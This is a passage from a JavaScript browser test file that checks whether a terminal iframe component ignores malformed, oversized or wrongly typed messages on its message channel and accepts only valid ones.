      await page.waitForFunction(() => heard.gone === 1 && !document.querySelector('iframe'))
      await page.context().close()
    })

    test('the page believes only facts that can be true', async () => {
      const page = await openPage()
      const heard = await page.evaluate(async () => {
        const { openTerminal } = await import('/page/terminal-frame.js')
        const channel = new MessageChannel()
        const heard = []
        const tell = (name) => (value) => heard.push([name, value])
        // The frame never gets its port: this test holds it, and says anything.
        globalThis.MessageChannel = function () { return { port1: channel.port1, port2: new ArrayBuffer(1) } }
        const terminal = openTerminal(document.body, { title: 'x', typed: tell('typed'), answered: tell('answered'), left: () => heard.push(['left']), sized: tell('sized'), drawn: tell('drawn'), gone() {} })
        const bytes = (size) => new Uint8Array(size).fill(65)
        const say = async (...said) => {
          for (const one of said) channel.port2.postMessage(one)
          await new Promise((done) => setTimeout(done, 100))
        }
        await say(null, 1, 'x', [], { typed: 1 }, { typed: 'x' }, { typed: [65] }, { typed: bytes(0) }, { typed: bytes(2 ** 20 + 1) }, { answered: 'x' }, { answered: bytes(2 ** 20 + 1) }, { left: 1 }, { drawn: 1 }, { drawn: -1 }, { cols: 1, rows: 5 }, { cols: 5, rows: 0 },
          { cols: 1e9, rows: 5 }, { cols: 5.5, rows: 5 }, { cols: '80', rows: 24 })
        terminal.write(new Uint8Array(10))
        await say({ drawn: 11 }, { drawn: 10 }, { drawn: 1 }, { typed: bytes(2) }, { answered: bytes(1) }, { left: true }, { cols: 80, rows: 24 })
        return heard.map(([name, value]) => [name, value instanceof Uint8Array ? [...value] : value])
      })
      assert.deepEqual(heard, [['drawn', 10], ['typed', [65, 65]], ['answered', [65]], ['left', undefined], ['sized', { cols: 80, rows: 24 }]])
      await page.context().close()
    })
  })
}
